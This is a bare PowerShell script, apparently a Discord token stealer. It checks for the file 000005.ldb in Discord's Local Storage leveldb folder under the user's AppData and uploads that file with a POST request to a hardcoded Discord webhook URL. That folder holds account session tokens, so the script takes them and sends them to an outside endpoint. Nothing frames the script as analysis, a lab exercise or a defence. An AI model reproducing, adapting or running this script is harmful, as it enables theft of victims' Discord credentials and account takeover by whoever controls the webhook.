$t="$env:appdata\Discord\Local Storage\leveldb\000005.ldb"
$w="https://discord.com/api/webhooks/1522886562856308837/rbLT4tNuvzMOm5kdbQZp7JMFDbeVZ0-erdqNn5zxNPQsupKd8tQM20dCk2nqi_98fbMD"
if(Test-Path $t){
    $formData = @{
        file = Get-Item $t 
    }
    Invoke-WebRequest -Uri $w -Method Post -Form $formData
}
